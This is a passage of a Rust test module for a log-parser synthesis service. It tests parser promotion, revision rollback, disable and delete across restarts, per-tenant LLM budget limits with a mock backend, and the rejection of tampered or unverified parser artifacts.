            "promote_parser_yaml_with_options MUST reject parser.yaml with dead SEM006 binding"
        );
        assert!(
            reject_promote
                .diagnostics
                .iter()
                .any(|e| e.code == "SEM006_SILENT_NULL"),
            "expected SEM006_SILENT_NULL in promote diagnostics: {:?}",
            reject_promote.diagnostics
        );

        // 2. Promoting the VALID parser.yaml with embedded `ir:` MUST persist `meta.ir.is_some()`
        //    on disk (`forge_meta.json`), in `self.tracked`, AND survive restart reload!
        let ok_promote = synth
            .promote_parser_yaml_with_options(
                &reg,
                &artifact.parser_yaml,
                Some("tenant-gate3"),
                Some("fp-valid-ir"),
                &[],
                Some("acme_gate3_http"),
                &samples,
                Some("test"),
                Some(&auto_dir),
                false,
                false,
            )
            .expect("valid promote succeeds");
        assert!(
            ok_promote.promoted,
            "valid parser.yaml with embedded IR must promote: {:?}",
            ok_promote.rejection_reason
        );

        let persisted_yaml_path = PathBuf::from(
            ok_promote
                .persisted_path
                .as_deref()
                .expect("persisted path present"),
        );
        let meta_path = persisted_yaml_path
            .parent()
            .unwrap()
            .join(FORGE_META_FILENAME);
        let meta_on_disk: ForgePersistedMeta =
            serde_json::from_str(&fs::read_to_string(&meta_path).unwrap())
                .expect("forge_meta.json deserializes");
        assert!(
            meta_on_disk.ir.is_some(),
            "promoted parser forge_meta.json MUST persist meta.ir.is_some()"
        );
        assert_eq!(
            meta_on_disk.ir.as_ref().unwrap().parser_name,
            parsed_ok.ir.as_ref().unwrap().parser_name
        );

        let tracked = synth
            .get_tracked_record_for_tenant("tenant-gate3", &ok_promote.parser_name)
            .expect("tracked record exists");
        assert!(
            tracked.ir.is_some(),
            "in-memory AutoForgedParserRecord MUST preserve ir.is_some() for subsequent drift repairs"
        );

        // Restart reload preserves `ir.is_some()` too.
        let reg_restarted = ParserRegistry::new();
        let synth_restarted = ForgeAutoSynthesizer::offline();
        let reload_rep = synth_restarted
            .load_persisted_auto_parsers(&reg_restarted, &auto_dir)
            .expect("reload auto parsers");
        assert_eq!(reload_rep.loaded_ok, 1);
        let reloaded_tracked = synth_restarted
            .get_tracked_record_for_tenant("tenant-gate3", &ok_promote.parser_name)
            .expect("reloaded tracked record exists");
        assert!(reloaded_tracked.ir.is_some());
    }

    /// Build a valid 5-Gate-passing IR-backed HTTP parser YAML carrying a distinct
    /// `metadata.product.version` tag (`ver_tag`) so tests can prove atomic live rollback between v1 and v2!
    pub(crate) fn versioned_http_parser_yaml(parser_name: &str, ver_tag: &str, samples: &[String]) -> String {
        use ocsf_forge::ir::{FieldBinding, GoldenSample, StatusRule, TransformOp};
        use ocsf_forge::types::{DetectedFormat, EnvelopeKind};

        let mut cases = BTreeMap::new();
        cases.insert("get".to_string(), (3, "Get".to_string()));
        cases.insert("post".to_string(), (6, "Post".to_string()));
        cases.insert("delete".to_string(), (2, "Delete".to_string()));

        let ir = OcsfParserIr {
            parser_name: parser_name.to_string(),
            source_type: parser_name.to_string(),
            vendor_name: "Acme".to_string(),
            product_name: "EdgeGateway".to_string(),
            ocsf_version: "1.10.0".to_string(),
            framing: FramingSpec {
                envelope: EnvelopeKind::None,
                format: DetectedFormat::Json,
                regex_templates: Vec::new(),
            },
            router: RouterSpec {
                discriminator_path: None,
                discriminator_normalize: None,
                branches: vec![BranchSpec {
                    name: "http".to_string(),
                    match_values: Vec::new(),
                    match_conditions: Vec::new(),
                    class_uid: 4002,
                    class_name: "HTTP Activity".to_string(),
                    category_uid: 4,
                    category_name: "Network Activity".to_string(),
                    activity: ActivityRule::Mapped {
                        source: TransformOp::Path {
                            segments: vec!["method".into()],
                        },
                        cases,
                        default_id: 99,
                        default_name: "Other".to_string(),
                    },
                    time: Some(TransformOp::ParseTimestamp {
                        input: Box::new(TransformOp::Path {
                            segments: vec!["timestamp".into()],
                        }),
                        format_hint: None,
                    }),
                    status: Some(StatusRule {
                        source: TransformOp::Path {
                            segments: vec!["status_code".into()],
                        },
                        failure_values: vec!["400".into(), "403".into(), "404".into(), "500".into()],
                        success_values: vec!["200".into(), "201".into(), "204".into()],
                        emit_disposition: false,
                    }),
                    severity_source: None,
                    bindings: vec![
                        FieldBinding {
                            target_path: "src_endpoint.ip".into(),
                            transform: TransformOp::IpGuard {
                                input: Box::new(TransformOp::Path {
                                    segments: vec!["client_ip".into()],
                                }),
                            },
                            omit_if_empty: true,
                        },
                        FieldBinding {
                            target_path: "http_request.http_method".into(),
                            transform: TransformOp::Uppercase {
                                input: Box::new(TransformOp::Path {
                                    segments: vec!["method".into()],
                                }),
                            },
                            omit_if_empty: true,
                        },
                        FieldBinding {
                            target_path: "http_request.user_agent".into(),
                            transform: TransformOp::Path {
                                segments: vec!["user_agent".into()],
                            },
                            omit_if_empty: true,
                        },
                        FieldBinding {
                            target_path: "http_request.url.hostname".into(),
                            transform: TransformOp::HostnameGuard {
                                input: Box::new(TransformOp::Path {
                                    segments: vec!["host".into()],
                                }),
                            },
                            omit_if_empty: true,
                        },
                        FieldBinding {
                            target_path: "dst_endpoint.hostname".into(),
                            transform: TransformOp::HostnameGuard {
                                input: Box::new(TransformOp::Path {
                                    segments: vec!["host".into()],
                                }),
                            },
                            omit_if_empty: true,
                        },
                        FieldBinding {
                            target_path: "http_request.url.path".into(),
                            transform: TransformOp::Path {
                                segments: vec!["path".into()],
                            },
                            omit_if_empty: true,
                        },
                        FieldBinding {
                            target_path: "http_request.url.url_string".into(),
                            transform: TransformOp::Path {
                                segments: vec!["full_url".into()],
                            },
                            omit_if_empty: true,
                        },
                        FieldBinding {
                            target_path: "http_response.code".into(),
                            transform: TransformOp::ToInt {
                                input: Box::new(TransformOp::Path {
                                    segments: vec!["status_code".into()],
                                }),
                            },
                            omit_if_empty: true,
                        },
                        FieldBinding {
                            target_path: "traffic.bytes_out".into(),
                            transform: TransformOp::ToInt {
                                input: Box::new(TransformOp::Path {
                                    segments: vec!["bytes_out".into()],
                                }),
                            },
                            omit_if_empty: true,
                        },
                        FieldBinding {
                            target_path: "metadata.product.name".into(),
                            transform: TransformOp::Constant {
                                value: JsonValue::String("AcmeRevGW".to_string()),
                            },
                            omit_if_empty: true,
                        },
                        FieldBinding {
                            target_path: "metadata.product.version".into(),
                            transform: TransformOp::Constant {
                                value: JsonValue::String(ver_tag.to_string()),
                            },
                            omit_if_empty: true,
                        },
                    ],
                    explicit_profiles: Vec::new(),
                }],
            },
            golden_samples: samples
                .iter()
                .map(|raw| GoldenSample {
                    raw: raw.clone(),
                    expect_class_uid: 4002,
                    expect_activity_id: None,
                })
                .collect(),
        };

        let vrl = compile_ir_to_vrl_with_contract(&ir, OcsfContract::global())
            .expect("compile versioned HTTP IR");
        ocsf_forge::vrl_compiler::render_parser_yaml(&ir, &vrl)
            .expect("render versioned HTTP parser.yaml")
    }

    #[test]
    fn nan_6098_promote_archives_revisions_and_rollback_restores_v1_atomically() {
        let reg = ParserRegistry::new();
        let bridge = ForgeAutoSynthesizer::offline();
        let tmp = tempfile::tempdir().unwrap();
        let auto_dir = auto_parsers_dir_for_data_dir(tmp.path());
        let samples = unknown_http_samples();
        let fp = structural_fingerprint(&samples[0]);
        let ingest_ms = chrono::Utc::now().timestamp_millis();

        let yaml_v1 = versioned_http_parser_yaml("acme_rev_gw_ocsf", "v1-tag", &samples);
        let yaml_v2 = versioned_http_parser_yaml("acme_rev_gw_ocsf", "v2-tag", &samples);

        // 1. Promote v1
        let p1 = bridge
            .promote_parser_yaml_with_options(
                &reg,
                &yaml_v1,
                Some("tenant-rev"),
                Some(&fp),
                &[],
                Some("acme_rev_gw"),
                &samples,
                Some("test-v1"),
                Some(&auto_dir),
                false,
                false,
            )
            .expect("promote v1 succeeds");
        assert!(p1.promoted, "v1 promote failed: {:?}", p1.rejection_reason);
        let rec_v1 = reg.parse_raw_for_tenant("tenant-rev", None, &samples[0], ingest_ms, 0);
        assert_eq!(rec_v1.class_uid, 4002);
        assert_eq!(rec_v1.payload["metadata"]["product"]["version"], "v1-tag");

        // 2. Promote v2
        let p2 = bridge
            .promote_parser_yaml_with_options(
                &reg,
                &yaml_v2,
                Some("tenant-rev"),
                Some(&fp),
                &[],
                Some("acme_rev_gw"),
                &samples,
                Some("test-v2"),
                Some(&auto_dir),
                false,
                false,
            )
            .expect("promote v2 succeeds");
        assert!(p2.promoted, "v2 promote failed: {:?}", p2.rejection_reason);
        let rec_v2 = reg.parse_raw_for_tenant("tenant-rev", None, &samples[0], ingest_ms, 0);
        assert_eq!(rec_v2.class_uid, 4002);
        assert_eq!(rec_v2.payload["metadata"]["product"]["version"], "v2-tag");

        // 3. list_parser_revisions returns immutable v1 and v2 on disk!
        let revs = bridge
            .list_parser_revisions(&auto_dir, "tenant-rev", "acme_rev_gw_ocsf")
            .expect("list revisions");
        assert_eq!(revs.len(), 2);
        assert_eq!(revs[0].version, 1);
        assert!(!revs[0].active);
        assert_eq!(revs[1].version, 2);
        assert!(revs[1].active);
        let rev_dir = auto_dir
            .join(REVISIONS_SUBDIR)
            .join("tenant-rev")
            .join("acme_rev_gw_ocsf");
        assert!(rev_dir.join("v1.yaml").is_file());
        assert!(rev_dir.join("v2.yaml").is_file());
        assert_eq!(fs::read_to_string(rev_dir.join("v1.yaml")).unwrap(), yaml_v1);
        assert_eq!(fs::read_to_string(rev_dir.join("v2.yaml")).unwrap(), yaml_v2);

        // 4. rollback_parser(v1) restores v1 atomically in ParserRegistry AND appends immutable v3!
        let rb = bridge
            .rollback_parser(&reg, &auto_dir, "tenant-rev", "acme_rev_gw_ocsf", 1)
            .expect("rollback to v1 succeeds");
        assert_eq!(rb.rolled_back_to_version, 1);
        assert_eq!(rb.new_revision, 3);
        assert!(rb.generation > p2.generation.unwrap());

        let rec_after_rb = reg.parse_raw_for_tenant("tenant-rev", None, &samples[0], ingest_ms, 0);
        assert_eq!(rec_after_rb.class_uid, 4002);
        assert_eq!(
            rec_after_rb.payload["metadata"]["product"]["version"],
            "v1-tag",
            "live ParserRegistry must immediately switch back to v1!"
        );

        let revs_after = list_parser_revisions(&auto_dir, "tenant-rev", "acme_rev_gw_ocsf").unwrap();
        assert_eq!(revs_after.len(), 3);
        assert_eq!(revs_after[2].version, 3);
        assert!(revs_after[2].active);
        assert_eq!(revs_after[2].rollback_from_version, Some(1));
        // v1 and v2 archive files remain 100% immutable!
        assert_eq!(fs::read_to_string(rev_dir.join("v1.yaml")).unwrap(), yaml_v1);
        assert_eq!(fs::read_to_string(rev_dir.join("v2.yaml")).unwrap(), yaml_v2);
    }

    #[test]
    fn nan_6098_disable_persists_across_restart_and_delete_cleans_up() {
        let reg = ParserRegistry::new();
        let bridge = ForgeAutoSynthesizer::offline();
        let tmp = tempfile::tempdir().unwrap();
        let auto_dir = auto_parsers_dir_for_data_dir(tmp.path());
        let samples = unknown_http_samples();
        let fp = structural_fingerprint(&samples[0]);
        let ingest_ms = chrono::Utc::now().timestamp_millis();

        let yaml = versioned_http_parser_yaml("acme_toggle_ocsf", "v1", &samples);
        let promoted = bridge
            .promote_parser_yaml_for_tenant(
                &reg,
                &yaml,
                "tenant-toggle",
                Some(&fp),
                &[],
                Some("acme_toggle"),
                &samples,
                Some("test"),
                Some(&auto_dir),
            )
            .expect("promote succeeds");
        assert!(promoted.promoted);

        // Live traffic parses to 4002 before disabling.
        let before = reg.parse_raw_for_tenant("tenant-toggle", None, &samples[0], ingest_ms, 0);
        assert_eq!(before.class_uid, 4002);

        // 1. Disable: immediately removed from live routing via atomic ArcSwap!
        let dis = bridge
            .set_parser_disabled(&reg, Some(&auto_dir), "tenant-toggle", "acme_toggle_ocsf", true)
            .expect("disable succeeds");
        assert!(dis.disabled);
        assert!(reg.is_auto_parser_disabled("tenant-toggle", "acme_toggle_ocsf"));

        let while_disabled =
            reg.parse_raw_for_tenant("tenant-toggle", None, &samples[0], ingest_ms, 0);
        assert_eq!(
            while_disabled.class_uid, 0,
            "disabled parser must NOT route live traffic"
        );
        let hinted_disabled = reg.parse_raw_for_tenant(
            "tenant-toggle",
            Some("acme_toggle_ocsf"),
            &samples[0],
            ingest_ms,
            0,
        );
        assert_eq!(hinted_disabled.class_uid, 0);

        // 2. Restart: load_persisted_auto_parsers respects disabled marker & does NOT reactivate!
        let reg_restart = ParserRegistry::new();
        let bridge_restart = ForgeAutoSynthesizer::offline();
        let load_rep = bridge_restart
            .load_persisted_auto_parsers(&reg_restart, &auto_dir)
            .expect("reload succeeds");
        assert_eq!(load_rep.total_found, 1);
        assert_eq!(load_rep.loaded_ok, 0);
        assert_eq!(load_rep.disabled_skipped, 1);
        let after_restart =
            reg_restart.parse_raw_for_tenant("tenant-toggle", None, &samples[0], ingest_ms, 0);
        assert_eq!(
            after_restart.class_uid, 0,
            "disabled parser MUST stay disabled across restart"
        );

        // 3. Re-enable after restart: compiles from disk & reactivates live routing!
        let reen = bridge_restart
            .set_parser_disabled(
                &reg_restart,
                Some(&auto_dir),
                "tenant-toggle",
                "acme_toggle_ocsf",
                false,
            )
            .expect("re-enable succeeds");
        assert!(!reen.disabled);
        let after_reenable =
            reg_restart.parse_raw_for_tenant("tenant-toggle", None, &samples[0], ingest_ms, 0);
        assert_eq!(after_reenable.class_uid, 4002);

        // 4. Delete: unloads from registry, removes tracked record, deletes disk dir cleanly!
        let del = bridge_restart
            .delete_parser(
                &reg_restart,
                Some(&auto_dir),
                "tenant-toggle",
                "acme_toggle_ocsf",
            )
            .expect("delete succeeds");
        assert!(del.removed_from_registry);
        assert!(del.removed_from_disk);
        assert!(del.generation.is_some());
        assert!(!auto_dir
            .join("tenant-toggle")
            .join("acme_toggle_ocsf")
            .exists());
        assert!(bridge_restart
            .get_tracked_record_for_tenant("tenant-toggle", "acme_toggle_ocsf")
            .is_none());

        let after_del =
            reg_restart.parse_raw_for_tenant("tenant-toggle", None, &samples[0], ingest_ms, 0);
        assert_eq!(after_del.class_uid, 0);

        let reg_after_del = ParserRegistry::new();
        let bridge_after_del = ForgeAutoSynthesizer::offline();
        let reload_after_del = bridge_after_del
            .load_persisted_auto_parsers(&reg_after_del, &auto_dir)
            .unwrap();
        assert_eq!(reload_after_del.total_found, 0);
        assert_eq!(reload_after_del.loaded_ok, 0);
    }

    /// Counting mock LLM backend that delegates IR synthesis to `DeterministicBackend` while
    /// reporting non-offline name, atomic call counter, and deterministic token usage!
    struct CountingMockLlmBackend {
        calls: Arc<std::sync::atomic::AtomicUsize>,
    }

    #[async_trait::async_trait]
    impl SynthesizerBackend for CountingMockLlmBackend {
        fn name(&self) -> &str {
            "mock-llm-provider"
        }

        async fn synthesize(&self, req: &SynthesisRequest<'_>) -> Result<OcsfParserIr> {
            self.calls.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            ocsf_forge::backend::DeterministicBackend.synthesize(req).await
        }

        async fn synthesize_with_usage(
            &self,
            req: &SynthesisRequest<'_>,
        ) -> Result<(OcsfParserIr, TokenUsage)> {
            let ir = self.synthesize(req).await?;
            Ok((
                ir,
                TokenUsage {
                    input_tokens: 10_000,
                    output_tokens: 2_000,
                    cache_read_tokens: 0,
                    cache_creation_tokens: 0,
                    llm_calls: 1,
                },
            ))
        }
    }

    #[tokio::test]
    async fn nan_6098_forge_daemon_offline_first_min_samples_and_per_tenant_budget_breaker() {
        let reg = ParserRegistry::new();
        let tmp = tempfile::tempdir().unwrap();
        let auto_dir = auto_parsers_dir_for_data_dir(tmp.path());
        let ingest_ms = 1_787_083_500_000i64;

        let llm_calls = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let llm_bridge = Arc::new(ForgeAutoSynthesizer::with_backend(
            ForgeConfig {
                max_rounds: 2,
                ..ForgeConfig::default()
            },
            Arc::new(CountingMockLlmBackend {
                calls: Arc::clone(&llm_calls),
            }),
        ));

        // --- Part 1: Offline-first $0 auto-forge + min_samples gating ---
        let http_samples = unknown_http_samples();
        let proc_samples = unknown_process_samples();

        // Feed only 2 events of proc_samples (< min_samples=5) -> MUST NOT forge!
        for i in 0..2 {
            let rec = reg.parse_raw_for_tenant(
                "tenant-off",
                None,
                &proc_samples[i % proc_samples.len()],
                ingest_ms + i as i64,
                0,
            );
            assert_eq!(rec.class_uid, 0);
        }
        // Feed 6 events of http_samples (>= min_samples=5) -> MUST forge $0 offline!
        for i in 0..6 {
            let rec = reg.parse_raw_for_tenant(
                "tenant-off",
                None,
                &http_samples[i % http_samples.len()],
                ingest_ms + 100 + i as i64,
                0,
            );
            assert_eq!(rec.class_uid, 0);
        }

        let cfg_offline = ForgeDaemonConfig {
            enabled: true,
            interval_secs: 60,
            min_samples: 5,
            auto_promote: true,
            max_llm_calls_per_tenant_per_day: 2,
            max_daily_usd_per_tenant: 5.0,
            ..ForgeDaemonConfig::default()
        };
        let daemon_offline = ForgeDaemon::new(cfg_offline, Arc::clone(&llm_bridge));
        let rep1 = daemon_offline.run_once(&reg, Some(&auto_dir)).await;

        assert_eq!(rep1.buckets_scanned, 2);
        assert_eq!(rep1.buckets_eligible, 1, "only >= min_samples bucket qualifies");
        assert_eq!(rep1.auto_forged_offline, 1);
        assert_eq!(rep1.auto_forged_llm, 0);
        assert_eq!(rep1.promoted_count, 1);
        assert_eq!(
            llm_calls.load(std::sync::atomic::Ordering::SeqCst),
            0,
            "$0 offline forge MUST NOT invoke LLM backend or burn quota!"
        );
        assert_eq!(daemon_offline.tenant_budget_usage("tenant-off"), (0, 0.0));
        let st1 = daemon_offline.status();
        assert!(st1.enabled);
        assert_eq!(st1.cycles_run, 1);
        assert_eq!(st1.auto_forged_offline, 1);
        assert_eq!(st1.auto_forged_llm, 0);
        assert!(st1.last_cycle_ms.is_some());

        // Promoted offline parser routes live HTTP traffic cleanly, while proc feed stays quarantined.
        assert_eq!(
            reg.parse_raw_for_tenant("tenant-off", None, &http_samples[0], ingest_ms + 500, 0)
                .class_uid,
            4002
        );
        assert_eq!(
            reg.parse_raw_for_tenant("tenant-off", None, &proc_samples[0], ingest_ms + 500, 0)
                .class_uid,
            0
        );

        // --- Part 2: Per-tenant daily LLM budget circuit breaker (Tenant A throttled, Tenant B proceeds!) ---
        let reg2 = ParserRegistry::new();
        let tmp2 = tempfile::tempdir().unwrap();
        let auto_dir2 = auto_parsers_dir_for_data_dir(tmp2.path());

        // Give Tenant A two distinct qualifying buckets (max_llm_calls = 1 -> 1st succeeds, 2nd trips breaker!)
        for i in 0..4 {
            reg2.parse_raw_for_tenant(
                "tenant-a",
                None,
                &http_samples[i % http_samples.len()],
                ingest_ms + i as i64,
                0,
            );
            reg2.parse_raw_for_tenant(
                "tenant-a",
                None,
                &proc_samples[i % proc_samples.len()],
                ingest_ms + 100 + i as i64,
                0,
            );
            // Give Tenant B one qualifying bucket -> MUST still succeed even when Tenant A is throttled!
            reg2.parse_raw_for_tenant(
                "tenant-b",
                None,
                &http_samples[i % http_samples.len()],
                ingest_ms + 200 + i as i64,
                0,
            );
        }

        // Inject AlwaysFailingBackend as Stage-1 offline engine to force LLM escalation cleanly.
        let failing_offline_engine = ForgeEngine::with_backend(
            ForgeConfig {
                max_rounds: 1,
                ..ForgeConfig::default()
            },
            Arc::new(AlwaysFailingBackend),
        );
        let cfg_llm = ForgeDaemonConfig {
            enabled: true,
            interval_secs: 60,
            min_samples: 4,
            auto_promote: false, // stage drafts by default!
            max_llm_calls_per_tenant_per_day: 1,
            max_daily_usd_per_tenant: 5.0,
            ..ForgeDaemonConfig::default()
        };
        let daemon_llm = ForgeDaemon::new(cfg_llm, Arc::clone(&llm_bridge))
            .with_offline_engine(failing_offline_engine);

        let rep2 = daemon_llm.run_once(&reg2, Some(&auto_dir2)).await;
        assert_eq!(rep2.auto_forged_offline, 0);
        // 1 LLM call for Tenant A (2nd bucket throttled) + 1 LLM call for Tenant B = 2 total!
        assert_eq!(rep2.auto_forged_llm, 2);
        assert_eq!(rep2.staged_count, 2);
        assert_eq!(rep2.promoted_count, 0, "auto_promote=false must stage drafts, not promote");
        assert_eq!(rep2.budget_throttled_tenants, vec!["tenant-a".to_string()]);
        assert_eq!(llm_calls.load(std::sync::atomic::Ordering::SeqCst), 2);

        let (a_calls, a_usd) = daemon_llm.tenant_budget_usage("tenant-a");
        let (b_calls, b_usd) = daemon_llm.tenant_budget_usage("tenant-b");
        assert_eq!(a_calls, 1);
        assert!(a_usd > 0.0);
        assert_eq!(b_calls, 1);
        assert!(b_usd > 0.0);

        let st2 = daemon_llm.status();
        assert_eq!(st2.staged_count, 2);
        assert!(st2.budget_throttled_tenants.contains(&"tenant-a".to_string()));
        assert!(!daemon_llm.list_staged_drafts(Some("tenant-b")).is_empty());
        assert!(!daemon_llm.list_staged_drafts(Some("tenant-a")).is_empty());
    }

    #[test]
    fn nan_6098_forge_daemon_config_env_parsing() {
        let def = ForgeDaemonConfig::from_lookup(|_| None);
        assert!(!def.enabled);
        assert_eq!(def.interval_secs, 60);
        assert_eq!(def.min_samples, 10);
        assert!(!def.auto_promote);
        assert_eq!(def.max_llm_calls_per_tenant_per_day, 20);
        assert!((def.max_daily_usd_per_tenant - 5.0).abs() < f64::EPSILON);

        let custom = ForgeDaemonConfig::from_lookup(|k| match k {
            "NANO_FORGE_DAEMON_ENABLED" => Some("true".to_string()),
            "NANO_FORGE_DAEMON_INTERVAL_SECS" => Some("30".to_string()),
            "NANO_FORGE_DAEMON_MIN_SAMPLES" => Some("25".to_string()),
            "NANO_FORGE_DAEMON_AUTO_PROMOTE" => Some("1".to_string()),
            "NANO_FORGE_DAEMON_MAX_LLM_CALLS_PER_TENANT_PER_DAY" => Some("7".to_string()),
            "NANO_FORGE_DAEMON_MAX_DAILY_USD_PER_TENANT" => Some("1.75".to_string()),
            _ => None,
        });
        assert!(custom.enabled);
        assert_eq!(custom.interval_secs, 30);
        assert_eq!(custom.min_samples, 25);
        assert!(custom.auto_promote);
        assert_eq!(custom.max_llm_calls_per_tenant_per_day, 7);
        assert!((custom.max_daily_usd_per_tenant - 1.75).abs() < f64::EPSILON);
    }

    #[tokio::test]
    async fn nan_6099_forge_daemon_persists_budgets_across_restart_and_records_repair_tokens() {
        let tmp = tempfile::tempdir().unwrap();
        let auto_dir = auto_parsers_dir_for_data_dir(tmp.path());
        let ingest_ms = 1_787_083_500_000i64;

        let llm_calls = Arc::new(std::sync::atomic::AtomicUsize::new(0));
        let llm_bridge = Arc::new(ForgeAutoSynthesizer::with_backend(
            ForgeConfig {
                max_rounds: 2,
                ..ForgeConfig::default()
            },
            Arc::new(CountingMockLlmBackend {
                calls: Arc::clone(&llm_calls),
            }),
        ));

        let http_samples = unknown_http_samples();
        let proc_samples = unknown_process_samples();

        // 1. Daemon instance #1 uses 1 of 1 allowed daily LLM calls for `tenant-persist`.
        let reg1 = ParserRegistry::new();
        for i in 0..4 {
            reg1.parse_raw_for_tenant(
                "tenant-persist",
                None,
                &http_samples[i % http_samples.len()],
                ingest_ms + i as i64,
                0,
            );
        }
        let cfg = ForgeDaemonConfig {
            enabled: true,
            interval_secs: 60,
            min_samples: 4,
            auto_promote: false,
            max_llm_calls_per_tenant_per_day: 1,
            max_daily_usd_per_tenant: 5.0,
            ..ForgeDaemonConfig::default()
        };
        let mk_failing_offline = || {
            ForgeEngine::with_backend(
                ForgeConfig {
                    max_rounds: 1,
                    ..ForgeConfig::default()
                },
                Arc::new(AlwaysFailingBackend),
            )
        };
        let daemon1 = ForgeDaemon::new(cfg.clone(), Arc::clone(&llm_bridge))
            .with_offline_engine(mk_failing_offline());
        let rep1 = daemon1.run_once(&reg1, Some(&auto_dir)).await;
        assert_eq!(rep1.auto_forged_llm, 1);
        assert_eq!(llm_calls.load(std::sync::atomic::Ordering::SeqCst), 1);

        let budget_file = auto_dir.join(DAEMON_BUDGET_FILENAME);
        assert!(
            budget_file.is_file(),
            "ForgeDaemon must persist budgets to {}",
            budget_file.display()
        );
        let (calls1, usd1) = daemon1.tenant_budget_usage("tenant-persist");
        assert_eq!(calls1, 1);
        assert!(usd1 > cfg.min_usd_per_llm_call);

        // 2. Simulated restart: brand-new ForgeDaemon loads `.daemon_budget.json` and immediately
        //    throttles `tenant-persist` without making another LLM call!
        let reg2 = ParserRegistry::new();
        for i in 0..4 {
            reg2.parse_raw_for_tenant(
                "tenant-persist",
                None,
                &proc_samples[i % proc_samples.len()],
                ingest_ms + 500 + i as i64,
                0,
            );
        }
        let daemon2 = ForgeDaemon::new(cfg.clone(), Arc::clone(&llm_bridge))
            .with_offline_engine(mk_failing_offline());
        let loaded = daemon2.load_persisted_budgets(&auto_dir);
        assert_eq!(loaded, 1);
        let (reloaded_calls, reloaded_usd) = daemon2.tenant_budget_usage("tenant-persist");
        assert_eq!(reloaded_calls, 1);
        assert!((reloaded_usd - usd1).abs() < 1e-9);

        let rep2 = daemon2.run_once(&reg2, Some(&auto_dir)).await;
        assert_eq!(rep2.auto_forged_llm, 0);
        assert_eq!(
            rep2.budget_throttled_tenants,
            vec!["tenant-persist".to_string()]
        );
        assert_eq!(
            llm_calls.load(std::sync::atomic::Ordering::SeqCst),
            1,
            "restarted daemon MUST honor persisted daily budget and skip LLM call"
        );

        // 3. Drift repair returns real `token_usage` on `DriftCheckOutcome` (never hardcoded zero)!
        let repair_reg = ParserRegistry::new();
        let base_yaml = versioned_http_parser_yaml("acme_repair_tok_ocsf", "v1", &http_samples);
        let repair_outcome = llm_bridge
            .repair_and_maybe_promote_with_engine(
                None,
                &repair_reg,
                &base_yaml,
                &http_samples,
                "tenant-repair-tok",
                &[],
                Some("acme_repair_tok_ocsf"),
                Some(&auto_dir),
                false,
            )
            .await
            .expect("drift repair succeeds");
        let usage = repair_outcome
            .token_usage
            .expect("DriftCheckOutcome must surface real TokenUsage");
        assert_eq!(usage.input_tokens, 10_000);
        assert_eq!(usage.output_tokens, 2_000);
        assert_eq!(usage.llm_calls, 1);
    }

    #[tokio::test]
    async fn b2_b15_b6_bridge_enforces_ir_match_reverify_on_promote_and_daemon_flap_breaker() {
        let samples = unknown_http_samples();
        let valid_yaml = versioned_http_parser_yaml("b2_guard_ocsf", "v1", &samples);

        // 1. Valid IR-backed YAML passes validate_parser_yaml
        let ok_rep = validate_parser_yaml(&valid_yaml, &samples, None).expect("validate valid");
        assert!(ok_rep.passed, "valid IR-backed YAML must pass: {:?}", ok_rep.verification.errors);

        // 2. B2: Tampering parser_vrl while keeping benign IR MUST fail with IR_VRL_MISMATCH!
        let parsed = parse_parser_yaml(&valid_yaml).unwrap();
        let tampered_vrl = format!("{}\n.message = \"tampered\"\n", parsed.parser_vrl);
        let tampered_yaml = ocsf_forge::vrl_compiler::render_parser_yaml(
            parsed.ir.as_ref().unwrap(),
            &tampered_vrl,
        )
        .unwrap();
        let tamper_rep = validate_parser_yaml(&tampered_yaml, &samples, None).unwrap();
        assert!(!tamper_rep.passed, "tampered parser_vrl diverging from IR must fail");
        assert!(
            tamper_rep
                .verification
                .errors
                .iter()
                .any(|e| e.code == "IR_VRL_MISMATCH"),
            "expected IR_VRL_MISMATCH, got: {:?}",
            tamper_rep.verification.errors
        );

        // 3. B2: Raw hand-written VRL without `ir:` is rejected by default (`RAW_VRL_REQUIRES_IR`),
        //    and even with `allow_raw_vrl=true` still blocks `abort` / `assert`!
        let raw_no_ir = format!(
            "name: raw_only_ocsf\nocsf_version: \"1.10.0\"\nparser_vrl: |\n{}\n",
            parsed
                .parser_vrl
                .lines()
                .map(|l| format!("  {l}"))
                .collect::<Vec<_>>()
                .join("\n")
        );
        let raw_rep = validate_parser_yaml(&raw_no_ir, &samples, None).unwrap();
        assert!(!raw_rep.passed, "raw VRL without IR must be rejected by default");
        assert!(
            raw_rep
                .verification
                .errors
                .iter()
                .any(|e| e.code == "RAW_VRL_REQUIRES_IR"),
            "expected RAW_VRL_REQUIRES_IR, got: {:?}",
            raw_rep.verification.errors
        );
        let raw_abort = "name: raw_abort_ocsf\nocsf_version: \"1.10.0\"\nparser_vrl: |\n  if contains(string!(.message), \"x\") { abort }\n  . = {}\n";
        let abort_rep = validate_parser_yaml_with_options(raw_abort, &samples, None, true).unwrap();
        assert!(!abort_rep.passed, "raw VRL with abort must fail even with allow_raw_vrl=true");
        assert!(!abort_rep.verification.gate1_compile_ok);

        // 4. B15: promote_verified_artifact MUST NOT trust a forged `verification.passed = true`!
        let reg = ParserRegistry::new();
        let bridge = ForgeAutoSynthesizer::offline();
        let mut forged_art = bridge
            .engine()
            .forge(&samples, Some("b15_forged"))
            .await
            .unwrap();
        // Tamper VRL to a broken stub while falsely setting verification.passed = true
        forged_art.parser_vrl = ". = { \"class_uid\": 0, \"raw_data\": \"x\" }".to_string();
        forged_art.verification.passed = true;
        forged_art.verification.errors.clear();
        let promote_res = bridge
            .promote_verified_artifact(&reg, forged_art, "tenant-b15", "fp:b15", &samples, None)
            .expect("returns structured rejection");
        assert!(
            !promote_res.promoted,
            "promote_verified_artifact MUST refuse tampered artifact even when verification.passed=true"
        );
        assert!(promote_res.rejection_reason.is_some());

        // 5. B6: DriftPolicy defaults & per-parser promotion cooldown / flap breaker
        let def_policy = DriftPolicy::default();
        assert_eq!(def_policy.min_events, 100);
        assert_eq!(def_policy.min_drift_samples, 5);
        assert_eq!(def_policy.min_promote_interval_secs, 3_600);

        let flap_bridge = ForgeAutoSynthesizer::offline().with_drift_policy(DriftPolicy {
            min_events: 5,
            min_drift_samples: 1,
            min_promote_interval_secs: 3_600,
            ..DriftPolicy::default()
        });
        let flap_reg = ParserRegistry::new();
        let fp = structural_fingerprint(&samples[0]);
        let v1 = flap_bridge
            .forge_and_hotswap_for_tenant_with_hint(
                &flap_reg,
                "tenant-flap",
                &fp,
                Some("flap_edge"),
                &samples,
                None,
            )
            .await
            .unwrap();
        assert!(v1.promoted);
        let now_ms = chrono::Utc::now().timestamp_millis();
        for i in 0..10u32 {
            let line = format!(
